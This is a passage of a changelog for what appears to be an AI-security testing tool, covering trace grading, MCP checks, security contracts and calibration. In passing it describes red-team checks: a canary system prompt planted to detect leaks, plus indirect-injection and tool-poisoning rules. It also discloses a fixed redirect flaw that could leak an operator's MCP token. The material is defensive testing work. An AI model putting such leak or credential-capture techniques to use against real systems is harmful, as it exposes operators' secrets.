example, so `Registry.targets()` came back empty in every install and the path a
third party would use was never exercised. `examples/custom_rule` now ships one, and
its suite asserts both halves.

**A run pointed at an unreadable calibrations file exited `1` with a stack trace.**
Exit `1` means *policy failed*, so a pipeline reading exit codes would have reported
a security regression when the only thing wrong was a broken JSON file — a wrong
verdict, which is worse than a crash. It now refuses with `3` and a sentence, like a
profile or a contract that will not load.

**A recorded calibration was written to the run document and never read back.** The
serializer wrote it; the loader dropped it. So `guardana run inspect` said
"confidence not measured" over a document that plainly contained the measurement,
and `diff` could not have seen a judge whose calibration changed. A field written and
never read is not a half-feature — it is a document whose two halves disagree about
what the run recorded.

**`guardana run inspect` never showed the calibration at all.** Even once the loader
kept it, the human path was blind: the whole point of the feature is that a reader
opening a run sees how honest the judge's confidence was, and it arrived only for
whoever parsed the JSON themselves. An evaluator nobody measured now says so rather
than being left out, so a reader cannot assume the ones listed are all of them.

**Two installed packs claiming one manifest name silently lost one of them.**
Discovery keyed manifests by declared name, so the second vanished — a pack that
stops being validated without saying so. The contract compiler refuses exactly this
shape for two contracts producing one rule id; `pack validate` now validates both and
reports the collision.

**`guardana rule test` graded fixtures with default configuration** while the runner
grades with the profile's `rule_config`. A rule configured in `guardana.yaml` was
verified in a shape the pipeline never executes, so a green fixture said nothing
about the rule that actually runs.

### Changed

**The roadmap carries the documentation site**, with the decision the design settles:
prose stays markdown with YAML frontmatter, facts stay generated from the registry as
JSON, and the interactivity worth building is a generated rule explorer rather than a
docs theme. See `docs/design/documentation-site.md`.

## [0.18.0] - 2026-08-11 — what a third party needs before the API freezes

### Added

**`guardana rule test` — a rule's own samples, run as a command, including the one
nobody writes.** "Every rule ships a positive *and* a negative fixture" has been
project law since 0.1 and a `pytest` convention in practice — which meant the engine
could not see those fixtures, and nothing could repeat the proof for a pack this
repository never shipped. That is precisely the third party's problem. `Rule.fixtures()`
makes them data: declared in a YAML rule's `fixtures:` block, or returned from a
Python plugin using the doubles `guardana.core.testing` already ships.

**The third outcome is the whole point.** A rule that cannot fire is caught by a
positive sample and a rule that fires on everything by a negative one; **a rule that
cannot say "I could not tell" is caught by nothing**, and it is the one that will
eventually report clean about something it never examined. So a rule declaring no
`inconclusive` fixture exits `2`, and so does a rule declaring none at all — a
command built to disprove false greens cannot print "ok" over an empty set of cases
in its own output. `--write-corpus` turns a fixture set into the labelled corpus
`calibrate` measures a judge against, dropping `inconclusive` samples and saying how
many, because a sample with no known outcome cannot measure accuracy against
anything.

**51 rules ship and 5 are fully sampled.** A gate pins that number so it can only
rise, and `guardana rule test 'guardana.*'` reports the rest as `indeterminate`,
truthfully. Writing 46 more sets in an afternoon would mean writing them to move a
counter, and a fixture written for that reason is a test that cannot fail.

**`guardana pack validate`, and a versioned pack manifest.** 1.0 entry criterion 8
asks in these words that a third party be able to run it against a release
candidate. `guardana-pack.yaml` ships *inside* the package — `pack validate` runs
against an installed distribution, and `pyproject.toml` is not in a wheel — and
declares two things: which extension API the pack needs, and what it provides.

**`extension_api` is versioned separately from the product, and refuses in both
directions.** In 0.x the product's minor breaks API by design, so a pack pinned to
`guardana>=0.17,<0.18` would need re-releasing on every minor even when nothing it
touches moved; this integer moves only when `Rule`, `Evaluator`, `Target` or
`Finding` change shape. Too old and too new get different messages and one outcome:
refuse to load. A "close enough" acceptance is worse than no declaration, because it
is the point at which an author stops checking. `provides:` is compared against what
the entry points really register, and the missing direction is the one that matters —
a pack promising a check it does not register leaves a team believing something runs
that does not. Guardana's own pack ships a manifest and goes through the same door;
its `provides:` block is generated from the registry, because 56 hand-maintained ids
is how every stale count here began.

**`guardana calibrate --record`, and the field that was never filled.**
`CalibrationRecord` has been in the run manifest since the manifest existed, has
always been serialized, and until now nothing outside a test ever constructed one:
every saved run said `"calibration": null` for every evaluator. A field in a
persisted schema no production path fills is a promise the document makes and never
keeps — and here it is the promise a judge-graded verdict most needs. `--record`
writes the measurement, a profile's `calibrations:` block picks it up, and a run now
carries the Brier score, the ECE, **the date it was measured and a digest of the
corpus** — because a judge model gets replaced under the same name, and a score with
no date describes an evaluator that may not exist any more. An unreliable
measurement is refused rather than recorded: the manifest carries the number, not
the caveat.

**`docs/usage-calibrate.md` exists.** `calibrate` shipped in 0.5 and was documented
by one sentence in `product-status.md` — so for `Evaluator`, one of the four
extension points 1.0 freezes, there was nothing to write an extension *from*, which
is 1.0 entry criterion 6 failing quietly. Two of the three things the roadmap asked
for here already worked: `--evaluator` has always taken any registered id including a
third party's, and `--corpus` has always taken anyone's labelled set.

### Changed

**Adding fixtures to a rule does not change its digest.** `taxonomy:` was excluded
from `declaration_digest` in 0.12 after leaving it in made every rule announce
"changed definition" the release an OWASP edition landed. `fixtures:` is excluded
for the same reason and before paying the same cost twice: sampling a rule that was
never sampled is not a different test, and leaving it in would have made this release
report all 51 rules as changed against every saved run from before it.

**The README is shorter, and every count in it is now pinned to the registry.**
`test_readme_rule_table.py` covered the family table and the headline beside it and
stopped there — so the first line under the badges offered "47 security checks to
start" through the releases that took the number to 51, three screens above a table
that said 51 correctly. A count is not covered because it is *near* a covered one.
The lede, the extension-point sentence and the quickstart transcript are pinned now
too, and `docs/writing-rules.md` no longer says "of the 32 built-in rules" — that was
the *runtime* count promoted to a total, two true numbers rearranged into a false
sentence.

The reference material that duplicated `docs/` — the twelve-command table, the
extensibility walkthrough, the collector's full feature list — is now a sentence and
a link. The rule-family table stayed: it is machine-pinned, and trading a checkable
claim for prose is the wrong direction for this repository.

### Added

**`llms.txt` on guardana.dev, generated from the documentation map.** A model asked
what this project is could previously only read the landing page's markup;
[`/llms.txt`](https://guardana.dev/llms.txt) hands it the documentation instead —
the summary, the honest-verdict property, and every page with the sentence that
describes it, as raw markdown URLs rather than rendered HTML.

It is **generated from `docs/index.md`**, which is the part worth stating: that file
is already the curated map, already describes every page, and every link in it is
already checked against the filesystem. So a page added to the docs appears here for
free, one removed disappears, and the hand-written second list — the shape of every
stale claim this repository has had to fix — never exists.
`scripts/generate_llms_txt.py --check` joins `sync_site.py` and `generate_docs.py` in
the freshness test and in `release.py`.

**A share card, and the Open Graph tags to point at it.** Links to guardana.dev
rendered as bare URLs in Slack, X and LinkedIn: `og:image`, `og:url` and
`twitter:card` were absent, and a crawler resolves nothing against the page it
fetched. `site/og.png` is rendered from `scripts/og_card.html`, which is committed
beside it so the card can be re-rendered rather than reverse-engineered.

**The card states no rule count on purpose.** A number rendered into a PNG is a claim
no gate here can read, and this repository has now had that number go stale on the
landing page, in the README and in the GitHub repository description. So the image
carries the four verbs and the licence, and the test refuses a count in the card's
*source* rather than waiting to find one in the pixels. It also reads the PNG's own
header, so a card re-rendered at a different size cannot sit beside meta tags
claiming the old dimensions, and it refuses a `.assetsignore` that would exclude
either file from the deploy — the opposite of the mistake that once published
`site/README.md`.

**A design document for a documentation site on guardana.dev**
(`docs/design/documentation-site.md`), closing
the open item at the end of `site/README.md`. It argues that the interactivity worth
building is a *generated rule explorer* rather than a docs theme, that prose stays
markdown while facts stay generated from the registry — the answer to "should docs
live in YAML" is no for the first and already-yes for the second — and it states the
constraint that decides the shape: `site/_headers` sets `script-src 'none'` as a
product claim, so free-text search costs that claim on the docs subtree and
pre-rendered filtering does not. Proposed, not agreed.

## [0.17.1] - 2026-08-10 — three things 0.17.0 said that were not true

An audit of the release, done by running it rather than by reading it. Every item
below was found by pointing a command at a real file and reading the artifact; two
of them are wrong *sentences* rather than wrong verdicts, which is the class a green
test suite is structurally unable to see.

### Fixed

**A contract's coverage demand survived the policy that switched the assertion off —
a false red.** `rules.exclude:` matching a compiled assertion dropped its rule from
the run and left its requirement standing, so the run went `indeterminate` for
missing evidence that no surviving check would have read. Measured on one trace: exit
`0` with the assertion deleted from the contract, exit `2` with the assertion present
and its rule excluded, with the same six rules run and seven skipped either way.
Identical work, opposite verdict.

This project treats a false red as seriously as a false green, and for the same
reason: a tool that accuses a run of missing coverage nobody asked for gets its
coverage demands turned off, and then it protects nothing. The implied demand now
lives and dies with the assertion — `wire_contracts` requires only the dimensions of
assertions the run will actually check, through a shared `refused_by_this_run`
predicate that a test holds against the plan the runner really builds. **`trace.require:`
is deliberately unchanged**: it is a demand the operator stated outright rather than
one implied by a check, so it stands whether or not a rule wants the dimension.

An excluded assertion is now also **printed** as excluded. Subtracting the demand
silently would have left `contracts: 1 assertion(s) apply to this execution` standing
over a green report about a rule nothing ran.

**`guardana trace inspect` counted rules a dimension is *needed by* and labelled the
column as what it *unlocks*.** Those are different numbers wherever a rule wants two
dimensions: `guardana.trace.unapproved_side_effect` needs approvals *and* side
effects, so against a producer recording neither it was counted under both while
instrumenting either alone unlocked nothing. A team budgeting instrumentation read
`approval: 1 rule(s)` and would have gained no check for the work. The table now
carries both counts — `needed by` and `unlocks` — and the JSON gains an additive
`unlocks` key beside `licenses`, which keeps its meaning.

**`guardana.trace.cross_tenant_retrieval` said no document carried a tenant when the
documents were the labelled half.** One sentence covered two different gaps: a query
with no tenant, and a query with one where no returned document has any. A real
LlamaIndex run is the first case — `source_nodes` each carry a tenant and the
`Response` carries none — so the decline sent a team to instrument the side that was
already done. The verdict was right and the instruction was wrong; the two cases are
now counted and reported apart.

### Changed

**The measured reach of security contracts is now written down where it is decided.**
Against a real run from every shipped adapter — pydantic-ai 2.27.0, llama-index-core
0.14.23, crewai 1.15.14 — four of the five assertion kinds decline, because no
framework records approvals, delegations or side effects on its own. The declines are
the honest verdict working, and they also mean contracts today serve a team that
instruments its own agent. `docs/usage-contracts.md`, `ROADMAP.md`, the design
document and the landing page say so rather than leaving a reader to discover it in
a pipeline.

*Checked and deliberately left alone:* a contract directory picking up a stray
`.yaml` (fail-closed, and the message names the file and the reason); an explicitly
empty selector list reading as "all" (it widens, never narrows, and the loader
already refuses empty wherever empty would silence a check); `tenant_boundary`
reporting one finding per tenant beyond the first (one per site of the crossing, each
with its own span, which is the pattern the built-in retrieval rule already uses).

## [0.17.0] - 2026-08-10 — the evidence matrix, and the application's own threat model

### Added

**`guardana trace inspect` — what a recorded execution can answer at all.** The
trace design's central mechanism, that a producer which does not record a dimension
stops the rules needing it from running, has existed since 0.14 and was visible only
as a skip note on a run that had already happened. An operator could not gate on
it, because they could not see what was missing until a rule was missed. The new
command prints the matrix ahead of time: per dimension, whether the producer
**declares** it, how many **records** this execution carries, whether the profile
**requires** it, and how many installed rules it **licenses** — counted from the
registry, so a rule pack a team installed is included and the number cannot rot.

`declared` and `records` are separate columns because they are separate failures.
`declared: yes, records: 0` is an execution with nothing to approve and is gradable;
`declared: no` is an instrumentation gap where silence proves nothing. Collapsing
them would make the two indistinguishable, which is the one inference the trace
model exists to refuse. **There is no coverage percentage and there will not be
one** — a single number is compatible with having no identity evidence whatsoever,
and a team gating on a number rather than on a name ships the day the missing part
is the part that mattered. The command opens one file, writes no run document, and
reaches no network. See [`docs/usage-trace-inspect.md`](docs/usage-trace-inspect.md).

**`trace.require:` in `guardana.yaml` — evidence a run demands.** A producer that
does not record a required dimension makes the run `indeterminate`, never a pass,
and **no `fail_on_*` setting governs it**. Every other branch of the gate is behind
a switch, correctly: they cover checks nobody specifically asked for. This one was
asked for by name, and `fail_on_skipped` defaulting to off is exactly what would
otherwise have turned "the coverage I gate on was not there" into exit `0`. It
governs traces only — demanding that a file scan record approvals is a category
error, and reading it as one would make a shared config a `guardana scan` that can
never pass.

**Security contracts — the application's threat model, executable.** Rules are
tests, evaluators are judgement, targets are the system. The missing layer was what
an application is *allowed to do*: which principals exist, whose data is whose,
which actions need a human, which boundary may never receive a credential. No public
framework knows any of that, and "you can write a custom rule" stopped being a
differentiator once policy libraries became a mainstream red-team feature.

A contract is a versioned YAML file a team keeps in its own repository, loaded with
`--contract` (repeatable, directories accepted) or `contracts:` in `guardana.yaml`.
Five deterministic assertion kinds — `tenant_boundary`, `approval_required`,
`allowed_scopes`, `credential_boundary`, `forbidden_sink` — each compiled into an
ordinary `Rule`, so redaction, baselines, `diff`, the collector and the exit-code
contract all apply with no new path through the engine. Generated attacks aimed at
*breaking* an invariant are deliberately not part of this: the order is state the
invariant, prove it, then generate traffic. See
[`docs/usage-contracts.md`](docs/usage-contracts.md) and the design document,
`docs/design/security-contracts.md`, which
records what was rejected — a contract as a profile, a contract as a YAML rule, and
an evaluator seam that would have let a tenant boundary be graded by a language
model.

**The `coverage_shortfall` channel, and why it has no switch.** A contract assertion
whose dimension the producer does not record is skipped by the runner for a missing
capability — and a skip reaches the gate only through `fail_on_skipped`, which
defaults to `false`. So the default path for *"the contract you wrote could not be
checked at all"* was a clean report and exit `0`. That is now its own channel on the
result, it makes the run `indeterminate` unconditionally, and it is recorded in the
saved run under `run.coverage.shortfall` — because a run whose verdict is not
explained in its own evidence leaves `diff` and the collector holding a conclusion
with no cause. It is deliberately neither a `CheckError` (a framework that emits no
approval spans has malfunctioned in no way, and `fail_on_error` is a toggle) nor a
second copy of the skip.

**A contract can say "not mine" without that being a pass.** `applies_to.ai_system`
is matched against `--ai-system`, which the trace commands already take and never
guess. A contract about another system has its assertions recorded as **not
applicable** — the first `SkipReason` whose `is_coverage_gap` is `false`, because
nothing is missing — printed rather than dropped, and counted as coverage by
nothing. A contract that names a system when no `--ai-system` was given is
**refused** (exit `3`): "I cannot tell whether this applies" has two wrong answers
and no right one. And a run where contracts were loaded and *none* of them applied
is `indeterminate`, which is the wrong-file case and the only way the
not-applicable state could have become a silent green.

### Changed

- **Run schema v5.** `run.coverage.shortfall` records the coverage a run's operator
  demanded and did not get, and `rules_skipped[].reason` gains `not_applicable`. The
  second is why this is a version rather than an addition: the reason is read
  against a closed list, so a v4 reader handed a v5 document refuses it outright —
  which is correct, and exactly why the enum is not widened in place. A v4 run
  migrates forward in memory and through `guardana run migrate`; the shortfall
  arrives empty, which is what a v4 run knew, because nothing could demand coverage
  yet. Published as [`schemas/run-v5.schema.json`](schemas/run-v5.schema.json).
- The human report no longer prints `✓ No findings.` over a run with unmet coverage,
  and the JUnit report counts one as an `<error>` rather than leaving `errors="0"`.
  The tick is what people scroll for and what a CI dashboard reads.
- Evidence redaction covers the shortfall channel. Its detail is Guardana's own
  prose *about the user's material* — a target ref they chose, the AI system they
  named, the contract names they wrote — which is the same borrowed text
  `errors[].reason` carries, and leaving one channel out is precisely how the
  redactor covered three of four for four releases.

### Fixed

Two false verdicts found by auditing the new assertions rather than by a gate, both
in `approval_required`:

- **A false red on same-step approvals.** Approvals were only counted from *earlier*
  spans, so a producer recording the approval and the effect it authorised on one
  step — the common shape, since they are one decision — was accused of acting
  unapproved. A span has no internal order, so the rule was reading its own
  iteration order back as evidence. Approvals recorded on the step itself now count;
  an approval in a *later* span still does not, which is the audit trail written to
  look compliant.
- **`guardana diff` reported "no regression" over a run that could not answer.**
  Found by running the documented commands on two real files, not by a test: a run
  whose contract could not be checked produces exactly the finding list of one where
  the contract held, so subtracting them yields no change and the comparison exited
  `0` over a run that was `indeterminate` on its own. A pipeline gating on the
  comparison alone would have gone green. Unmet coverage now makes the comparison
  **incomplete**, which fails before any threshold is consulted — the same treatment,
  and the same reasoning, as a run stopped by an exhausted budget.
- **A false red on a mixed approver record.** With `approvers:` set, a step carrying
  one approval by the wrong approver and one by nobody recorded was reported as a
  finding. The unnamed one may have been the right approver, so that step is one
  this build cannot grade: it is now `inconclusive`, and a finding only when every
  matching approval names an approver and none of them matches.


## [0.16.0] - 2026-08-10 — MCP, as the specification now is

### Added

**Guardana speaks both revisions of MCP, and records which one it spoke.** The
specification revised on 2026-07-28 removed the `initialize` handshake and
protocol-level sessions, and made every request carry its own protocol version and
client capabilities in `_meta`. Guardana pinned `2025-11-25` and opened every
conversation with `initialize`, so against a server built to the current
specification it did not connect at all. It now settles which era a server is in
before asking it anything, and the negotiated revision lands in `coverage.protocols`
— so [`guardana diff`](docs/usage-diff.md) reports a server that moved between
revisions as *the reach changed* rather than as the system behaving differently.

The probe is one `server/discover` call, which is the method the newer revision
requires and the older one has never heard of. The cheaper route the HTTP binding
permits — send an ordinary request, read the body of a `400` — is **deliberately not
taken**: the specification warns that some older servers answer an era-ambiguous
method without a handshake, so a client that opened with `tools/list` would take
their manifest and write `2026-07-28` into a run manifest as a coverage claim no
server ever agreed to. Reasoning in
`docs/design/mcp-protocol-eras.md`.

**Guardana declares no client capabilities, which is a safety property.** Under the
new Multi Round-Trip Requests pattern a server asks for sampling, elicitation or a
root listing by returning them in a result — and it **MUST NOT** ask for a capability
the client did not declare. A client declaring none cannot be asked to run a model
completion or to prompt a human on the server's behalf. An interim `input_required`
result is refused rather than read, because it carries no `tools`: a reader that
shrugged would have recorded a server asking a question as a server offering nothing
to poison.

**`guardana.mcp.issuer_identification` (medium).** An authorization server whose
metadata does not advertise `authorization_response_iss_parameter_supported` gives a
client no way to tell that an authorization response came back from the issuer it
started the flow with. Validating a present `iss` is now a client `MUST` (RFC 9207),
and mix-up is the attack it exists to catch — a `MUST` a client cannot perform where
nothing is advertised.

**`guardana.mcp.cache_scope` (medium).** A server that refuses its tool manifest to
an unauthenticated caller and returns it to an authorized one declaring
`cacheScope: "public"` has made two declarations about one document that cannot both
be intended: any shared gateway on the path is invited to serve those tool
declarations to a caller the server would have refused. It grades **what the server
declares** and never goes looking for a cache, which would be reporting somebody
else's infrastructure.

**Dynamic Client Registration is not reported as a defect**, and there is a test that
says so. `2026-07-28` deprecates it in favour of Client ID Metadata Documents and
keeps it legal for at least twelve months; it remains the only registration route
some authorization servers offer, and reporting a supported feature as a defect is a
false red.

### Changed

**`guardana.mcp.session_binding` is silent against a server with no sessions.** A
conforming `2026-07-28` server mints none, so there is nothing to guess and nothing
to authenticate with: the invariant holds, and silence is what this codebase says
when it does. It previously reported `inconclusive — the server issues no session
id`, which under a policy that fails on indeterminate checks broke the build of the
team that had upgraded correctly.

A server that offers an older revision **alongside** the new one is still graded over
that older one. It answers `server/discover`, so the conversation settles as modern
and carries no session — while the same server keeps handing a predictable one to
every legacy client it serves, which is a live defect the modern half cannot show.

**A version mismatch is an outcome, never a pass.** Where client and server share no
revision, the authorization checks report `inconclusive` naming both version lists,
the manifest checks are skipped with the same sentence, and `protocols()` claims
nothing — so `fail_on_skipped` turns it into an indeterminate run.

**A `200` nobody could read is no longer read as a refusal.** A reply carrying
neither a result nor an error was folded into "the server declined", which is a pass
on a question that was never answered.

**Every MCP rule declares one more request** — the single `server/discover` that
settles the revision, bought once per run and shared by every rule that reads the
same observation.


## [0.15.0] - 2026-08-10 — the translators, and the field they proved was missing

### Added

**Tool calling through the LangChain adapter, which six rules were waiting for.** A
team probing a LangChain chat model got six skips and a coverage note, because the
adapter could send prose and nothing else. It now offers tools the way every provider
reads them, and replays a whole tool conversation — the assistant turn carrying the
calls, and each result paired to the call it answers. The `(role, content)` tuple form
this used before could express neither; LangChain raises `KeyError: 'tool_call_id'` on
the attempt, so an agentic rule replaying its own history died on the second turn.

Whether a given model *can* be offered tools is **measured, not assumed**:
`bind_tools` exists on every LangChain chat model and raises on the ones without a
function-calling API, so Guardana binds a throwaway tool once at construction — no
request, no token — and advertises `CALL_TOOLS` only if that worked. A model that
refuses keeps every text rule and skips the agentic ones with a reason, which
`fail_on_skipped` can turn into an indeterminate result.

**Three framework adapters as translators into `Trace`** —
`guardana.adapters.pydantic_ai`, `.llama_index`, `.crewai` — each turning a run its
framework already performed into the model the trace rules grade. None of the three
libraries is imported, and `guardana-core` gains no dependency; the shapes were read
by running the real libraries and are recorded, with versions, in
`docs/design/framework-adapters.md`.

They drive three *different* halves of the model, which is the point: PydanticAI
supplies messages with typed parts and a tool loop, LlamaIndex supplies retrieval with
a tenant and a score on every document, CrewAI supplies multi-agent invocations and
handoffs. **Each declares only the dimensions its framework really records.** A
PydanticAI trace does not claim to carry approvals, so the rule that grades unapproved
effects is skipped rather than reporting that it found none — and a run where nothing
could be checked says `0 rules ran — nothing was checked (this is not an all-clear)`
and exits `2`.

**Two rules over a recorded execution.** `guardana.trace.cross_tenant_retrieval` —
a retrieval performed for one tenant returned another tenant's document, which is the
deterministic half of the RAG work and the reason `Retrieval` carries a tenant on the
query *and* on each document. `guardana.trace.handoff_authority_expansion` — an agent
exercised a scope wider than the handoff carried to it. Both decline by name rather
than passing when the comparison cannot be made: an unlabelled corpus cannot be proven
not to have leaked, and a handoff that never recorded its scopes did not record that
none crossed. 47 built-in rules → 49.

### Changed

**Trace schema v1 → v2: `Span.agent`, because a multi-agent execution records who
acted and the model had nowhere to put it.** CrewAI names an agent on every task
output; the OpenTelemetry conventions have carried `gen_ai.agent.name` and
`gen_ai.agent.id` since they settled, and the trace design document listed them among
what Guardana reads — while nothing read them, because there was no field to read them
into. A crew of three agents over twenty steps has two handoffs and eighteen spans
whose actor the producer recorded and this dropped.

It is a named field rather than an `attributes` bag, and it is not folded into
`Identity`: an agent name is not a credential, and a crew whose agents are named must
not thereby satisfy the identity dimension and stop `session_as_identity` declining.
[`schemas/trace-v2.schema.json`](schemas/trace-v2.schema.json) is published;
`trace-v1` stays published, and a v1 file still reads — the migration says the field
is absent, which is what it was.

**The trace migration seam now hands its result to the reader.** It took the
already-parsed header's version and threw its own return value away, so a migration
that needed to change a field could not have. A seam nothing consumes is a seam nobody
would notice was broken, and the first real migration is where that surfaced.

**`Capability.READ_RETRIEVAL` and `READ_HANDOFFS`**, so the retrieval and handoff
dimensions gate their rules through the same table every other dimension uses.

### Documentation

**`--write-trace` writes a faithful copy, not a redacted one, and now says so.**
Redaction covers evidence — what leaves in a report, a SARIF file or a collector
envelope — and a trace being converted is input. Redacting it would change what the
rules then grade while the file still looked authoritative. An export holding customer
prompts or a key in a tool argument produces a converted file holding them too, in a
form that is easier to read than the original.

## [0.14.0] - 2026-08-09 — the domain model, and grading a run Guardana did not start

### Added

**A common `Trace` model, and two commands that read one.** Guardana has only ever
verified runs it started itself. The interesting failures happen in the runs it did
not: the documents your retriever returned were whatever the index held at 09:41, the
memory already contained a note from Tuesday, and the credential that reached the
third MCP server came from a delegation chain no prompt can recreate. A trace is the
only place those are visible.

`guardana.core.trace` is the domain model for one: model calls, messages with **typed
content parts** (so a multimodal carrier does not force a breaking change later), tool
offers, calls and results, retrieval queries and retrieved documents, identity and
scopes, delegation, consent, policy decisions, approvals, memory reads and writes,
external side effects, and agent handoffs. Design and rejected options:
`docs/design/trace-domain-model.md`.

**`guardana analyze-trace` reads a trace and grades it.** OpenTelemetry GenAI
semantic conventions are the interoperability base rather than a Guardana protocol —
a format nobody emits is a format nobody uses — read from OTLP/JSON, from an SDK file
exporter, and from all three generations of the message convention. It opens one file
and no socket.

**Seven rules over a recorded execution**, six of them existing because the model
carries a distinction that would otherwise be unrepresentable: a credential in a tool
argument, one credential crossing two trust boundaries (the token passthrough the MCP
work had to defer as invisible from outside a server), a token presented outside its
audience, a session standing in for an identity, a scope no consent granted, a policy
decision the run went ahead against, and a consequential effect nobody approved.

**`guardana import-observations` carries somebody else's results in as claims.**
garak, promptfoo, or a documented shape for an internal harness — read with their
provenance intact and landing in `unverified`, because Guardana did not send those
prompts and cannot grade what it did not observe. Their outcome stays in their terms:
promptfoo's `success: false` means *this assertion did not hold*, which is not the
same sentence as "the attack worked", and nothing here upgrades it into one. The
command **never exits `0`** — no rule ran, so "the policy passed" is a sentence that
run is not entitled to.

**The mechanism that makes all of it honest, stated once.** A trace records what an
application *chose* to record. When no approval appears before a payment, three worlds
fit the file: none was sought, the framework does not emit approval spans, or the
trace was cut short. Reading the absence as the first fires on every well-governed
system; reading it as the second passes on the one that skipped it. So a dimension the
producer does not record becomes an undeclared **capability**, the runner skips the
rules needing it with a reason, and `fail_on_skipped` turns the coverage hole into an
indeterminate result. What must not happen is six rules finding nothing in a file that
could not have contained it.

That mechanism also decided the layering twice. Reading the OpenTelemetry registry
produced the finding this design turns on — **the conventions carry the model-call
half of the domain and have no field for the other half**: no presented credential, no
token audience, no delegation boundary, no consent, no approval, no policy decision,
no side effect. `mcp.session.id` is the closest thing to an identity in the whole
registry, and a session id is precisely not one — so a session in a trace does *not*
make identity count as instrumented, or the session-as-authentication rule would
accuse a properly authenticated deployment of the thing its instrumentation never
mentioned.

Also in this work:

- **`schemas/trace-v1.schema.json`**, published and versioned like every other
  document a user keeps. A version this build cannot read is **refused**, not read as
  v1 — reading it anyway would drop the fields we do not know and grade what was left.
  A file with no version key is refused too: guessing is how an unversioned format
  acquires a version in name only. Unknown keys on a span are refused, because a
  misspelled `aprovals:` would leave the approval dimension declared and empty and the
  rule would then report a system that approved everything properly.
- **Credentials are named, never carried.** `CredentialRef` has no field for a value.
  A trace that records a raw token gets it hashed at the reader and the value
  discarded, so a producer's carelessness stops there rather than travelling into a
  report, a SARIF file and a collector envelope. Binary content is described — media
  type, size, URI, digest — never copied.
- **`scopes: []` and no `scopes` key are different facts**, throughout: one says the
  client was granted nothing, the other that nobody recorded what was granted. The
  first is checkable; the second makes a rule decline by name.
- **`--write-trace` converts any export into the native dialect**, which is how an
  operator adds the dimensions their framework does not emit.
- **`guardana.core.trace.bridge.as_trajectory`** reads a recorded run as the object
  the existing agentic evaluators already grade, carrying the truncation across so a
  trace that was cut short cannot be graded as a complete one.
- **`TargetKind.TRACE`** — a trace is neither an artifact nor an endpoint, and folding
  it into either would have offered the wrong rules a target they cannot read.
- **Saved run schema v4.** The new target kind is one more value in an enum version 3
  closed, and widening v3 in place would have changed a contract under a name that
  promised it had not. `run-v2` and `run-v3` stay published, the 3→4 migration is in
  the same chain as 1→2→3, and a run over a trace records
  `source.kind: imported_trace` — a field the manifest has had since v2 with nothing
  ever setting it.

**A cycle a green gate could not see.** `guardana.core.trace` must import nothing from
the target, report or evaluator layers: `TraceTarget` lives in the target package, and
importing any trace submodule runs the trace package's `__init__`, so a dependency
back closes `target → trace → evaluator → exchange → target` and every command dies at
import time. It happened during this work under a green `ruff` and a green
`mypy --strict` — neither analyses imports by performing them — and it is now pinned
by a test that reads what the package's `__init__` imports *and* imports every entry
point in a cold interpreter.

### Fixed

**A redirect carried the operator's MCP credential to whatever origin the server
named.** `--mcp-token-env` exists so a real bearer token reaches a real server, and
`urllib` copies every header onto a redirected request — it strips only
`Content-Length` and `Content-Type`. The address guard added in 0.13.0 re-checked
each hop and then let a permitted one leave with the token, so any MCP server under
test could answer `302` and be handed the credential of whoever was scanning it.
That is the same confused deputy the guard exists to refuse, pointed at the
credential instead of the address. A hop to another origin now arrives with no
`Authorization` and no `Mcp-Session-Id`; a hop within one origin is untouched,
because a server redirecting to its own path is ordinary. "Same origin" is one
definition in the engine now, shared with the rule that decides whether a metadata
document identifies the server it was served for — two copies of it would drift,
and the one that drifted would be reporting a conforming deployment as a finding.

**Two MCP rules stayed silent about something they never looked at.** Silence from
a rule means *the invariant holds*, which is why these rules have an `inconclusive`
channel at all:

- `guardana.mcp.scope_breadth` reported nothing when neither metadata document
  could be read — so a server whose scopes were never seen was indistinguishable
  from one whose scopes are narrow. `guardana.mcp.authorization_discovery` does
  report the missing document, but that is a different rule id, and a profile that
  excluded it turned the silence into the only answer.
- `guardana.mcp.authorization_discovery` said nothing about PKCE when the issuer
  named in a perfectly good resource document could not be fetched — every
  discovery address for it refused as unsafe to follow. A server aiming its client
  at the cloud metadata endpoint therefore came back clean on the requirement a
  conforming client **must refuse to proceed** without.

**`guardana plan probe` under-priced the run it was pricing.** `probe` plants a
fresh canary system prompt for every rule that needs one, with or without
`--system-prompt-file` — that is how the leak check works at all — while the plan
built its target without one. Every canary rule was therefore listed as skipped and
left out of the ceiling: `guardana.prompt.system_prompt_leak.canary` and
`guardana.scenario.indirect_injection` among them. A budget sized from that plan
stops the real run early, and a run that stops early reports no verdict. The plan
now assumes what `probe` will actually send. An upper bound that is too high refuses
a budget that would have fitted; this was the other direction.

**A probe's manifest recorded neither what it reached nor how it ran.**

- `probe` built its run document without a `TargetIdentity`, so every endpoint and
  MCP run saved a null fingerprint and an empty capability list — and the coverage
  fingerprint, whose stated job includes noticing "a target that lost a
  capability", could not see one. `scan` had been recording both since 0.12.0.
- `probe --concurrency N --mcp …` wrote `N` into the manifest and ran the rules one
  at a time. The setting is now passed to the runner, which the shared observation's
  lock already made safe.

**`McpServerTarget(command=[], allow_exec=True)` raised `IndexError`** from
formatting the reference before the transport could refuse an empty command. No
caller catches that, so a target that should decline with a sentence crashed with a
traceback.

### Changed

- **Four MCP references a rule did the work for but never declared.**
  `guardana.taxonomy` could not answer `MCP04`, `MCP06` or `MCP10` while the roadmap
  called them covered and named the rules that covered them. `agent.mcp_server_manifest`
  now carries `MCP04:2025` (drift from an approved pin is dependency tampering) and
  `MCP10:2025`; `prompt.mcp_tool_poisoning` carries `MCP03:2025` and `MCP10:2025`;
  `agent.tool_result_injection` carries `MCP06:2025`. A mapping is what makes a
  finding answerable in somebody else's audit, so a claim of coverage the registry
  cannot show is not a claim worth making.

### Documentation

- **The landing page's `plan probe` transcript had drifted** to `13 rule(s) would
  run, 0 skipped` — numbers no build has printed for several releases. It is now
  pinned by a test that runs the command and compares, which is the mechanism the
  rule *counts* on the same page have had since 0.11 and this transcript did not.
- **Three claims on the page and in `README.md` were wider than the code.**
  "grades every finding with a confidence" — a deterministic finding carries none,
  because there is nothing to be unsure about; "every finding maps to OWASP LLM Top
  10, MITRE ATLAS, and NIST" — the six MCP authorization rules map to OWASP MCP and
  OWASP Agentic; and `README.md` said the only network traffic is to the target,
  without the qualifier its own collector needs.
- **`ROADMAP.md` still listed as "next" two steps that shipped in 0.13.0**, and said
  all six MCP rules test a specification `MUST` when one grades a deployment fact the
  specification leaves `OPTIONAL` and one reads a `SHOULD`. The shipped steps are
  deleted per this project's own rule; every deferral they carried is kept, plus the
  two 0.13 left open without writing down — `monitor --mcp` and a saved MCP run in the
  compatibility corpus.
- **`FEATURES.md` pointed at `run-v2` while the writer emits `run-v3`**, and carried a
